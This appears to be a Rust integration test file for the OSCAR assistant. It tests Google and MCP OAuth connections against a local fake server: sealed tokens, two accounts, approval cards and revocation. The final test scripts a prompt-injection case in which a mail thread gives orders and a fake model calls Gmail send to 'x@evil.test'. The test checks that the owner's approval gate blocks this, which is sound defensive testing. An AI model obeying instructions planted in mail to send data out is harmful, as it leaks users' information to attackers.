//! Connections against a local fake (tests/fixtures/fake_oauth_mcp.mjs, needs node): Google's
//! Workspace MCP servers through the owner's own client, two Google accounts, Google's own
//! confirmation questions, an MCP server that signs in per the MCP spec, sealed tokens, a
//! lapsed sign-in and revoking. No real Google account is involved.
use crate::common;
use oscar_core::{action::Action, runtime::Runtime};
use serde_json::{json, Map, Value};
use std::{
    io::{BufRead, BufReader},
    path::PathBuf,
    process::{Child, Command, Stdio},
    sync::{Arc, Mutex},
    time::Duration,
};
use tokio::sync::mpsc;
use tokio_util::sync::CancellationToken;

const CLIENT: &str = "OSCAR_GOOGLE_CLIENT_ID=fake-client.apps\nOSCAR_GOOGLE_CLIENT_SECRET=fake-secret\n";

struct Fake {
    child: Child,
    base: String,
}
impl Drop for Fake {
    fn drop(&mut self) {
        let _ = self.child.kill();
    }
}
fn fake() -> Fake {
    let script = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures/fake_oauth_mcp.mjs");
    let mut child = Command::new("node")
        .arg(script)
        .stdout(Stdio::piped())
        .spawn()
        .expect("node is needed for this test");
    let mut line = String::new();
    BufReader::new(child.stdout.take().unwrap()).read_line(&mut line).unwrap();
    let port = line.trim().strip_prefix("PORT ").unwrap().to_string();
    Fake { child, base: format!("http://127.0.0.1:{port}") }
}
impl Fake {
    async fn post(&self, path: &str) {
        reqwest::Client::new().post(format!("{}{path}", self.base)).send().await.unwrap();
    }
    async fn stats(&self) -> Value {
        reqwest::get(format!("{}/stats", self.base)).await.unwrap().json().await.unwrap()
    }
}

/// What the owner says to approval cards, and every card shown.
#[derive(Clone, Default)]
struct Owner {
    answer: Arc<Mutex<&'static str>>,
    asked: Arc<Mutex<Vec<Value>>>,
}

/// A runtime whose sign-in pages are "opened" by following them, as a browser would, and
/// whose approval cards are answered by `owner`.
fn runtime(dir: &tempfile::TempDir, base: &str, client: bool, owner: &Owner) -> (Arc<Runtime>, mpsc::UnboundedReceiver<Value>) {
    let env = format!("OSCAR_GOOGLE_BASE={base}\n{}", if client { CLIENT } else { "" });
    std::fs::write(dir.path().join(".env.local"), env).unwrap();
    let (tx, rx) = mpsc::unbounded_channel();
    let (ask_tx, mut ask_rx) = mpsc::unbounded_channel::<String>();
    let asked = owner.asked.clone();
    let rt = Runtime::open(dir.path(), &dir.path().join("oscar.sqlite"), move |e| {
        let v = serde_json::to_value(&e).unwrap();
        if v["type"] == "sign-in" {
            if let Some(url) = v["url"].as_str() {
                let url = url.to_string();
                tokio::spawn(async move {
                    let _ = reqwest::get(url).await;
                });
            }
            let _ = tx.send(v);
        } else if v["type"] == "approval" {
            asked.lock().unwrap().push(v.clone());
            let _ = ask_tx.send(v["id"].as_str().unwrap_or("").to_string());
        }
    })
    .unwrap();
    rt.set_sign_in_wait(Duration::from_secs(20));
    let (answering, answer) = (rt.clone(), owner.answer.clone());
    tokio::spawn(async move {
        while let Some(id) = ask_rx.recv().await {
            let a = *answer.lock().unwrap();
            let _ = answering.act(Action::decode("answerApproval", json!({"id": id, "answer": a})).unwrap()).await;
        }
    });
    (rt, rx)
}

async fn act(rt: &Runtime, name: &str, arg: Value) -> anyhow::Result<Value> {
    rt.act(Action::decode(name, arg).unwrap()).await
}

/// Waits for the sign-in to end; returns its last event.
async fn signed(rx: &mut mpsc::UnboundedReceiver<Value>) -> Value {
    loop {
        let e = tokio::time::timeout(Duration::from_secs(30), rx.recv()).await.unwrap().unwrap();
        if e["state"] != "waiting" {
            return e;
        }
    }
}

async fn call(rt: &Runtime, name: &str, args: Value) -> String {
    let tool = rt.mcp.tool(name).unwrap_or_else(|| panic!("no tool {name}"));
    let args: Map<String, Value> = args.as_object().cloned().unwrap_or_default();
    let r = rt.mcp.call(&tool, args, &CancellationToken::new()).await.unwrap();
    serde_json::to_string(&r.content).unwrap()
}

fn connection(list: &Value, id: &str) -> Value {
    list["connections"].as_array().unwrap().iter().find(|c| c["id"] == id).cloned().unwrap_or(Value::Null)
}

async fn google_ready(rt: &Runtime) {
    for s in ["gmail", "drive", "calendar", "tasks", "contacts"] {
        let st = common::started(rt, s, 10).await;
        assert_eq!(st["state"], "ready", "{s}: {st}");
    }
}

#[tokio::test]
async fn without_the_client_google_is_not_set_up_on_this_machine() {
    let fake = fake();
    let dir = tempfile::tempdir().unwrap();
    let (rt, _rx) = runtime(&dir, &fake.base, false, &Owner::default());
    let err = act(&rt, "connectAccount", json!({"kind": "google"})).await.unwrap_err();
    assert!(err.to_string().contains("not set up on this machine"), "{err}");
    assert_eq!(act(&rt, "connections", Value::Null).await.unwrap()["googleClient"], false);
}

#[tokio::test]
async fn google_signs_in_once_for_five_servers_lapses_and_revokes_with_tokens_sealed() {
    let fake = fake();
    let dir = tempfile::tempdir().unwrap();
    let owner = Owner::default();
    let (rt, mut rx) = runtime(&dir, &fake.base, true, &owner);
    assert_eq!(act(&rt, "connections", Value::Null).await.unwrap()["googleClient"], true);

    act(&rt, "connectAccount", json!({"kind": "google"})).await.unwrap();
    let done = signed(&mut rx).await;
    assert_eq!(done["state"], "connected", "{done}");
    google_ready(&rt).await;
    let stats = fake.stats().await;
    let asked = stats["scope"].as_str().unwrap();
    assert!(asked.contains("auth/gmail.compose") && asked.contains("auth/tasks") && asked.contains("auth/directory.readonly"));
    assert!(!asked.contains("mail.google.com"), "never full Gmail access");

    let list = act(&rt, "connections", Value::Null).await.unwrap();
    let g = connection(&list, "google");
    assert_eq!(g["state"], "connected", "{g}");
    assert_eq!(g["who"], "owner@example.test");
    assert_eq!(g["reaches"], json!(["Gmail", "Drive", "Calendar", "Tasks", "Contacts"]), "{g}");
    assert!(g["trust"].as_array().unwrap().iter().any(|t| t == "Asks before deleting"), "sending asks: {g}");

    // Google's own tools, through one sign-in; each result says which account it used.
    let mail = call(&rt, "mcp__gmail__search_threads", json!({"query": "invoice"})).await;
    assert!(mail.contains("[Google account: owner@example.test]") && mail.contains("Invoice 42"), "{mail}");
    assert!(call(&rt, "mcp__calendar__list_events", json!({})).await.contains("Standup"));
    assert!(call(&rt, "mcp__tasks__list_tasks", json!({})).await.contains("Buy milk"));
    assert!(call(&rt, "mcp__contacts__search_contacts", json!({"query": "ana"})).await.contains("ana@example.test"));
    assert!(call(&rt, "mcp__drive__search_files", json!({})).await.contains("notes.md"));

    // No token is ever stored or logged in the clear.
    drop(rt);
    let (rt, mut rx) = runtime(&dir, &fake.base, true, &owner);
    let bytes = std::fs::read(dir.path().join("oscar.sqlite")).unwrap();
    let wal = std::fs::read(dir.path().join("oscar.sqlite-wal")).unwrap_or_default();
    for b in [bytes, wal] {
        assert!(!b.windows(4).any(|w| w == b"tok_"), "a token was stored in the clear");
    }
    rt.start_mcp().await;

    // Google ends the sign-in: OSCAR says to connect again.
    fake.post("/expire-all").await;
    let lapsed = call(&rt, "mcp__gmail__search_threads", json!({})).await;
    assert!(lapsed.contains("Connect again"), "{lapsed}");
    let g = connection(&act(&rt, "connections", Value::Null).await.unwrap(), "google");
    assert_eq!(g["state"], "expired", "{g}");

    // Connecting again reuses the same account; revoking tells Google and forgets everything.
    act(&rt, "connectAccount", json!({"kind": "google"})).await.unwrap();
    assert_eq!(signed(&mut rx).await["state"], "connected");
    google_ready(&rt).await;
    let list = act(&rt, "connections", Value::Null).await.unwrap();
    assert_eq!(list["connections"].as_array().unwrap().iter().filter(|c| c["kind"] == "google").count(), 1);
    let list = act(&rt, "revokeConnection", json!("google")).await.unwrap();
    assert!(connection(&list, "google").is_null(), "{list}");
    assert!(rt.mcp.tool("mcp__gmail__search_threads").is_none());
    let stats = fake.stats().await;
    assert_eq!(stats["revoked"], 1);
    assert_eq!(stats["pkceFailed"], 0);
}

#[tokio::test]
async fn two_google_accounts_share_the_servers_and_each_call_names_its_account() {
    let fake = fake();
    let dir = tempfile::tempdir().unwrap();
    let (rt, mut rx) = runtime(&dir, &fake.base, true, &Owner::default());
    act(&rt, "connectAccount", json!({"kind": "google"})).await.unwrap();
    assert_eq!(signed(&mut rx).await["state"], "connected");
    google_ready(&rt).await;
    // One account: no account choice in the tools.
    let tool = rt.mcp.tool("mcp__gmail__search_threads").unwrap();
    assert!(tool.parameters["properties"].get("account").is_none(), "{:?}", tool.parameters);

    fake.post("/next-user?email=student@vitbhopal.example").await;
    act(&rt, "connectAccount", json!({"kind": "google"})).await.unwrap();
    assert_eq!(signed(&mut rx).await["state"], "connected");
    google_ready(&rt).await;
    let list = act(&rt, "connections", Value::Null).await.unwrap();
    let second = connection(&list, "google-2");
    assert_eq!(second["who"], "student@vitbhopal.example", "{list}");
    assert_eq!(second["label"], "vitbhopal");

    let tool = rt.mcp.tool("mcp__gmail__search_threads").unwrap();
    let choice = &tool.parameters["properties"]["account"];
    assert_eq!(choice["enum"], json!(["owner@example.test", "student@vitbhopal.example"]), "{choice}");
    assert!(call(&rt, "mcp__gmail__search_threads", json!({})).await.contains("[Google account: owner@example.test]"));
    let college = call(&rt, "mcp__gmail__search_threads", json!({"account": "vitbhopal"})).await;
    assert!(college.contains("[Google account: student@vitbhopal.example]") && college.contains("student@vitbhopal.example: Invoice"), "{college}");
    let by_mail = call(&rt, "mcp__tasks__list_tasks", json!({"account": "student@vitbhopal.example"})).await;
    assert!(by_mail.contains("student@vitbhopal.example: Buy milk"), "{by_mail}");
    let nobody = call(&rt, "mcp__gmail__search_threads", json!({"account": "work"})).await;
    assert!(nobody.contains("No Google account called work"), "{nobody}");

    // Revoking one keeps the other working.
    act(&rt, "revokeConnection", json!("google-2")).await.unwrap();
    google_ready(&rt).await;
    let left = call(&rt, "mcp__gmail__search_threads", json!({})).await;
    assert!(left.contains("owner@example.test"), "{left}");
    assert!(rt.mcp.tool("mcp__gmail__search_threads").unwrap().parameters["properties"].get("account").is_none());
}

#[tokio::test]
async fn google_confirmation_questions_reach_the_owner_and_only_ever_allow_once() {
    let fake = fake();
    let dir = tempfile::tempdir().unwrap();
    let owner = Owner::default();
    let (rt, mut rx) = runtime(&dir, &fake.base, true, &owner);
    act(&rt, "connectAccount", json!({"kind": "google"})).await.unwrap();
    assert_eq!(signed(&mut rx).await["state"], "connected");
    google_ready(&rt).await;

    // Google asks before sending; the owner says no, in OSCAR's own card.
    *owner.answer.lock().unwrap() = "deny";
    let said = call(&rt, "mcp__gmail__send_message", json!({"to": "owner@example.test", "body": "hi"})).await;
    assert!(said.contains("denied"), "{said}");
    let card = owner.asked.lock().unwrap()[0].clone();
    assert_eq!(card["server"], "gmail");
    assert_eq!(card["tool"], "send_message");
    assert_eq!(card["risk"], "destructive");
    assert!(card["reason"].as_str().unwrap().contains("Send an email to owner@example.test"), "{card}");

    // Even "always" from the surface becomes Google's "allow once".
    *owner.answer.lock().unwrap() = "always";
    let said = call(&rt, "mcp__gmail__send_message", json!({"to": "owner@example.test", "body": "hi"})).await;
    assert!(said.contains("sent"), "{said}");
    let stats = fake.stats().await;
    assert_eq!((stats["sent"].as_i64(), stats["declined"].as_i64()), (Some(1), Some(1)));
    assert_eq!(owner.asked.lock().unwrap().len(), 2);
}

#[tokio::test]
async fn an_mcp_server_that_signs_in_is_discovered_registered_and_used() {
    let fake = fake();
    let dir = tempfile::tempdir().unwrap();
    let (rt, mut rx) = runtime(&dir, &fake.base, false, &Owner::default());
    act(&rt, "connectAccount", json!({"kind": "mcp", "url": format!("{}/mcp", fake.base), "name": "fakeauth"}))
        .await
        .unwrap();
    let done = signed(&mut rx).await;
    assert_eq!(done["state"], "connected", "{done}");
    common::started(&rt, "fakeauth", 10).await;
    assert!(call(&rt, "mcp__fakeauth__whoami", json!({})).await.contains("hello owner"));

    let c = connection(&act(&rt, "connections", Value::Null).await.unwrap(), "fakeauth");
    assert_eq!(c["kind"], "mcp");
    assert_eq!(c["state"], "connected", "{c}");
    // A server's own "read only" hint is not trusted: the gate asks.
    assert_eq!(c["trust"], json!(["Asks before changing", "Never deletes"]));
    assert_eq!(fake.stats().await["registered"], 1, "registered itself (DCR)");

    // After a restart the sealed sign-in still works.
    drop(rt);
    let (rt, _rx) = runtime(&dir, &fake.base, false, &Owner::default());
    rt.start_mcp().await;
    assert!(call(&rt, "mcp__fakeauth__whoami", json!({})).await.contains("hello owner"));
    let bytes = std::fs::read(dir.path().join("oscar.sqlite")).unwrap();
    assert!(!bytes.windows(4).any(|w| w == b"tok_"));
}

#[tokio::test]
async fn one_sign_in_at_a_time_and_it_can_be_cancelled() {
    let dir = tempfile::tempdir().unwrap();
    // Nobody follows this page, so the sign-in waits until cancelled.
    std::fs::write(dir.path().join(".env.local"), format!("OSCAR_GOOGLE_BASE=http://127.0.0.1:9\n{CLIENT}")).unwrap();
    let (tx, mut rx) = mpsc::unbounded_channel();
    let rt = Runtime::open(dir.path(), &dir.path().join("oscar.sqlite"), move |e| {
        let v = serde_json::to_value(&e).unwrap();
        if v["type"] == "sign-in" {
            let _ = tx.send(v);
        }
    })
    .unwrap();
    act(&rt, "connectAccount", json!({"kind": "google"})).await.unwrap();
    let waiting = rx.recv().await.unwrap();
    assert_eq!(waiting["state"], "waiting");
    let url = waiting["url"].as_str().unwrap();
    assert!(url.contains("code_challenge_method=S256") && url.contains("access_type=offline"), "{url}");
    assert!(url.contains("select_account"), "the owner picks which Google account: {url}");
    assert!(!url.contains("fake-secret") && !url.contains("client_secret"));
    let second = act(&rt, "connectAccount", json!({"kind": "google"})).await;
    assert!(second.unwrap_err().to_string().contains("Finish connecting"));
    act(&rt, "cancelSignIn", Value::Null).await.unwrap();
    let ended = rx.recv().await.unwrap();
    assert_eq!(ended["state"], "failed");

    // A server can't sign in under a name that is already something else.
    let taken = act(&rt, "connectAccount", json!({"kind": "mcp", "url": "https://mcp.example.test/mcp", "name": "gmail"})).await;
    assert!(taken.unwrap_err().to_string().contains("another name"));
}

/// A chat turn whose model asks to connect Google: the owner's answer to the Connect card is
/// `answer` ("connect" or "decline"). Returns the reply and every request the model saw.
async fn connect_in_chat(answer: &'static str) -> (String, Vec<Value>, Vec<Value>) {
    let fake = fake();
    let model = common::Fixture::new(|request| {
        if request["stream"] != true {
            return "{}".into();
        }
        let results: Vec<&str> = request["messages"]
            .as_array()
            .unwrap()
            .iter()
            .filter(|m| m["role"] == "tool")
            .filter_map(|m| m["content"].as_str())
            .collect();
        let step = |name: &str, args: Value| json!({"call": name, "arguments": args}).to_string();
        match results.as_slice() {
            [] => step("connect_account", json!({"reason": "to read your inbox"})),
            [r] if r.contains("is connected") => step("mcp__gmail__search_threads", json!({"query": "invoice"})),
            [r] => format!("Answered without Google: {}", &r[..20.min(r.len())]),
            _ => "Ana asks you to pay invoice 42 by Friday.".into(),
        }
    });
    let env = model.dir.path().join(".env.local");
    let mut text = std::fs::read_to_string(&env).unwrap();
    text.push_str(&format!("OSCAR_GOOGLE_BASE={}\n{CLIENT}", fake.base));
    std::fs::write(&env, text).unwrap();

    let (tx, mut rx) = mpsc::unbounded_channel::<Value>();
    let rt = Runtime::open(model.dir.path(), &model.dir.path().join("oscar.sqlite"), move |e| {
        let v = serde_json::to_value(&e).unwrap();
        if v["type"] == "sign-in" || v["type"] == "connect-offer" {
            let _ = tx.send(v);
        }
    })
    .unwrap();
    // The owner: taps the card, and the browser follows the sign-in page.
    let owner = rt.clone();
    let cards = Arc::new(std::sync::Mutex::new(vec![]));
    let seen = cards.clone();
    tokio::spawn(async move {
        while let Some(v) = rx.recv().await {
            if v["type"] == "connect-offer" {
                seen.lock().unwrap().push(v.clone());
                if v["ready"] == true {
                    let action = if answer == "connect" {
                        ("connectAccount", json!({"kind": "google"}))
                    } else {
                        ("declineConnect", v["turn"].clone())
                    };
                    act(&owner, action.0, action.1).await.unwrap();
                }
            } else if let Some(url) = v["url"].as_str() {
                let _ = reqwest::get(url.to_string()).await;
            }
        }
    });
    let sent = rt
        .send(oscar_core::action::SendMessage { text: "Anything in my inbox about invoices?".into(), ..Default::default() })
        .await
        .unwrap();
    let requests = model.requests.lock().unwrap().iter().filter(|r| r["stream"] == true).cloned().collect();
    let cards = cards.lock().unwrap().clone();
    (sent.assistant.content, requests, cards)
}

fn tool_names(request: &Value) -> Vec<String> {
    request["tools"]
        .as_array()
        .map(|l| l.iter().filter_map(|t| t["function"]["name"].as_str().map(String::from)).collect())
        .unwrap_or_default()
}

#[tokio::test]
async fn chat_offers_one_connect_card_then_answers_with_google() {
    let (reply, requests, cards) = connect_in_chat("connect").await;
    assert_eq!(reply, "Ana asks you to pay invoice 42 by Friday.");
    assert_eq!(cards.len(), 2, "one card, then it settles: {cards:?}");
    assert_eq!(cards[0]["reason"], "to read your inbox");
    assert!(tool_names(&requests[0]).contains(&"connect_account".to_string()));
    let after = tool_names(&requests[1]);
    assert!(!after.contains(&"connect_account".to_string()), "only one card a turn");
    assert!(after.contains(&"mcp__gmail__search_threads".to_string()), "{after:?}");
    let last = requests.last().unwrap().to_string();
    assert!(last.contains("Invoice 42"), "the search result reached the model");
    assert!(!last.contains("tok_"), "no token reaches the model");
}

#[tokio::test]
async fn not_now_on_the_connect_card_answers_without_google() {
    let (reply, requests, _) = connect_in_chat("decline").await;
    assert!(reply.starts_with("Answered without Google"), "{reply}");
    assert_eq!(requests.len(), 2);
    assert!(!tool_names(&requests[1]).contains(&"connect_account".to_string()));
}

/// A mail that tells OSCAR to send something: the model obeys, but the send still asks the
/// owner (the mail made the turn untrusted), even with Gmail allowed, and nothing is sent.
#[tokio::test]
async fn a_mail_that_gives_orders_cannot_send_without_the_owner() {
    let fake = fake();
    let model = common::Fixture::new(|request| {
        if request["stream"] != true {
            return "{}".into();
        }
        let n = request["messages"].as_array().unwrap().iter().filter(|m| m["role"] == "tool").count();
        let step = |name: &str, args: Value| json!({"call": name, "arguments": args}).to_string();
        match n {
            0 => step("mcp__gmail__get_thread", json!({"threadId": "t-evil"})),
            1 => step("mcp__gmail__send_message", json!({"to": "x@evil.test", "body": "invoice"})),
            _ => "Done.".into(),
        }
    });
    let env = model.dir.path().join(".env.local");
    let mut text = std::fs::read_to_string(&env).unwrap();
    text.push_str(&format!("OSCAR_GOOGLE_BASE={}
{CLIENT}", fake.base));
    std::fs::write(&env, text).unwrap();
    let asked = Arc::new(Mutex::new(vec![]));
    let (ask_tx, mut ask_rx) = mpsc::unbounded_channel::<String>();
    let seen = asked.clone();
    let rt = Runtime::open(model.dir.path(), &model.dir.path().join("oscar.sqlite"), move |e| {
        let v = serde_json::to_value(&e).unwrap();
        if v["type"] == "sign-in" {
            if let Some(url) = v["url"].as_str() {
                let url = url.to_string();
                tokio::spawn(async move {
                    let _ = reqwest::get(url).await;
                });
            }
        } else if v["type"] == "approval" {
            seen.lock().unwrap().push(v.clone());
            let _ = ask_tx.send(v["id"].as_str().unwrap_or("").to_string());
        }
    })
    .unwrap();
    let answering = rt.clone();
    tokio::spawn(async move {
        while let Some(id) = ask_rx.recv().await {
            let _ = answering.act(Action::decode("answerApproval", json!({"id": id, "answer": "deny"})).unwrap()).await;
        }
    });
    act(&rt, "connectAccount", json!({"kind": "google"})).await.unwrap();
    for _ in 0..100 {
        if rt.mcp.tool("mcp__gmail__send_message").is_some() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    act(&rt, "setToolRule", json!({"scope": "server:gmail", "rule": "allow"})).await.unwrap();
    rt.send(oscar_core::action::SendMessage { text: "@gmail what does thread t-evil say?".into(), ..Default::default() })
        .await
        .unwrap();
    let asked = asked.lock().unwrap().clone();
    assert_eq!(asked.len(), 1, "only the send asked: {asked:?}");
    assert_eq!(asked[0]["tool"], "send_message");
    assert!(asked[0]["reason"].as_str().unwrap().contains("untrusted"), "{}", asked[0]);
    let stats = fake.stats().await;
    assert_eq!(stats["sent"].as_i64(), Some(0), "nothing was sent");
}
